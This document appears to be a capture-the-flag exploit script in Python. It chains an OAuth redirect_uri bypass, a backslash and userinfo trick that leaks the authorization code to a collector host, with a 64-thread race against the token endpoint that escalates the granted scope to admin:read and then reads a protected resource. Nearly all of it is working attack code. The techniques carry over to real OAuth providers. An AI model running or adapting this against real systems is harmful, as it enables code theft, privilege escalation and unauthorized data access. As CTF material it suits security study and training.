#!/usr/bin/env python3
"""Redirace: redirect_uri userinfo/backslash bypass leaks the bot's code to the
callback inspector. The code is redeemed in a burst: the first request inserts
LIVE_GRANTS[code], concurrent requests that already passed the `used` check then
take the LIVE_GRANTS branch, where the requested scope is masked by
allowed_scopes (which contains admin:read)."""
import json
import secrets
import sys
import threading
import time
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://web.ctf.yogosha.com:8004"


def post(path, form):
    req = urllib.request.Request(BASE + path,
                                 data=urllib.parse.urlencode(form).encode(),
                                 headers={"Content-Type": "application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read())
        except Exception:
            return e.code, {}


def get(path):
    with urllib.request.urlopen(BASE + path, timeout=15) as r:
        return r.read()


def obtain_code():
    state = secrets.token_hex(8)
    redirect_uri = "http://console.passgate.htl\\@collector.passgate.htl:8004/cb"
    st, body = post("/par", {
        "client_id": "passgate-console",
        "redirect_uri": redirect_uri,
        "scope": "openid profile",
        "state": state,
    })
    if st != 200:
        print("par failed", st, body)
        return None
    for _ in range(30):
        time.sleep(1)
        hits = json.loads(get("/inspect?state=" + state)).get("captures", [])
        if hits and hits[-1].get("code"):
            return hits[-1]["code"]
    return None


def race(code):
    n = 64
    barrier = threading.Barrier(n)
    results = []
    lock = threading.Lock()

    def worker(i):
        scope = "openid profile" if i == 0 else "admin:read"
        barrier.wait()
        st, body = post("/token", {"grant_type": "authorization_code",
                                   "code": code, "scope": scope})
        with lock:
            results.append((st, body))

    threads = [threading.Thread(target=worker, args=(i,)) for i in range(n)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    return results


def main():
    for attempt in range(4):
        code = obtain_code()
        if not code:
            print("no code captured")
            return
        print("attempt", attempt, "code", code)
        for st, body in race(code):
            if isinstance(body, dict) and "admin:read" in body.get("scope", ""):
                tok = body["access_token"]
                req = urllib.request.Request(BASE + "/resource",
                                             headers={"Authorization": "Bearer " + tok})
                with urllib.request.urlopen(req, timeout=15) as r:
                    print("RESOURCE:", r.read().decode())
                return
        print("race missed, retrying")


if __name__ == "__main__":
    main()
